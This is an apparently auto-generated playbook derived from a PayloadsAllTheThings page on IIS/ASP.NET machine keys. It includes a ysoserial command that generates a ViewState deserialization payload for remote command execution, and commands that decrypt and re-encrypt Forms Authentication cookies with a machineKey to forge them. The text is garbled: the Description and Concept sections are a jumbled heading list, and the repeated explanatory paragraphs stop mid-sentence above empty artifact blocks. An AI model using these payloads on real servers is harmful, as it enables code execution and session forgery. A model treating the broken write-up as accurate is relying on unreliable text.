# IIS Machine Keys

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C9D42B25743FFA46`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: API Key Leaks/IIS-Machine-Keys.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/API%20Key%20Leaks/IIS-Machine-Keys.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** Unknown
**Difficulty:** 

## Description

Viewstate Format Machine Key Format And Locations Identify Known Machine Key Decode ViewState Generate ViewState For RCE MAC Is Not Enabled MAC Is Enabled And Encryption Is Disabled MAC Is Enabled And Encryption Is Enabled Edit Cookies With The Machine Key References

## Concept

Viewstate Format Machine Key Format And Locations Identify Known Machine Key Decode ViewState Generate ViewState For RCE MAC Is Not Enabled MAC Is Enabled And Encryption Is Disabled MAC Is Enabled And Encryption Is Enabled Edit Cookies With The Machine Key References

## Objective

Reproduce the documented solution for IIS Machine Keys and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Machine Key Format And Locations
- Machine Key Format And Locations (command 2)
- MAC Is Not Enabled
- Edit Cookies With The Machine Key

## Tools

python

## Phases

### analysis: Machine Key Format And Locations

A machineKey in IIS is a configuration element in ASP.NET that specifies cryptographic keys and algorithms used for encrypting and validating data, such as view state and forms authentication tokens. It ensures consistency and security across web applications, especially in web farm environments. The format of a machineKey is the following. The validationKey attribute specifies a hexadecimal string used to validate data, ensuring it hasn't been tampered with. The decryptionKey attribute provides

Documented artifact:

### analysis: Machine Key Format And Locations (command 2)

A machineKey in IIS is a configuration element in ASP.NET that specifies cryptographic keys and algorithms used for encrypting and validating data, such as view state and forms authentication tokens. It ensures consistency and security across web applications, especially in web farm environments. The format of a machineKey is the following. The validationKey attribute specifies a hexadecimal string used to validate data, ensuring it hasn't been tampered with. The decryptionKey attribute provides

Documented artifact:

### analysis: MAC Is Not Enabled

Perform the documented MAC Is Not Enabled step.

```bash
ysoserial.exe -o base64 -g TypeConfuseDelegate -f ObjectStateFormatter -c "cmd /c whoami"
```

### analysis: Edit Cookies With The Machine Key

If you have the machineKey but the viewstate is disabled. ASP.net Forms Authentication Cookies : liquidsec/aspnetCryptTools

```bash
# decrypt cookie
AspDotNetWrapper.exe --keypath C:\MachineKey.txt --cookie XXXXXXX_XXXXX-XXXXX --decrypt --purpose=owin.cookie --valalgo=hmacsha512 --decalgo=aes

# encrypt cookie (edit Decrypted.txt)
AspDotNetWrapper.exe --decryptDataFilePath C:\DecryptedText.txt
```

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `API Key Leaks/IIS-Machine-Keys.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/API%20Key%20Leaks/IIS-Machine-Keys.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
